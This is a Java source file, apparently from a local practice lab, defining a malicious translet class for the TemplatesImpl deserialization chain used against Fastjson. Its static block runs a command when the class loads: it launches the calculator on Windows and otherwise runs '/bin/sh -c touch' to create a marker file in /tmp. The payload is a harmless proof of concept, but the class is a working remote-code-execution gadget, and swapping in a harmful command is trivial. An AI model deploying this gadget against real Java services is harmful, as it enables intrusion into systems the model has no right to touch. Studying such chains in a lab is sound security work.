package com.nk7.demo.templates;

import com.sun.org.apache.xalan.internal.xsltc.DOM;
import com.sun.org.apache.xalan.internal.xsltc.TransletException;
import com.sun.org.apache.xalan.internal.xsltc.runtime.AbstractTranslet;
import com.sun.org.apache.xml.internal.dtm.DTMAxisIterator;
import com.sun.org.apache.xml.internal.serializer.SerializationHandler;

/**
 * TemplatesImpl 链用的恶意类（继承 AbstractTranslet），仅供本地靶场学习。
 */
public class RCETest extends AbstractTranslet {

    static {
        try {
            String os = System.getProperty("os.name", "").toLowerCase();
            if (os.contains("win")) {
                Runtime.getRuntime().exec("calc");
            } else {
                Runtime.getRuntime().exec(new String[]{"/bin/sh", "-c", "touch /tmp/fastjson-templates-lab"});
            }
        } catch (Throwable ignored) {
        }
    }

    public RCETest() {
    }

    @Override
    public void transform(DOM document, SerializationHandler[] handlers) throws TransletException {
    }

    @Override
    public void transform(DOM document, DTMAxisIterator iterator, SerializationHandler handler)
            throws TransletException {
    }
}
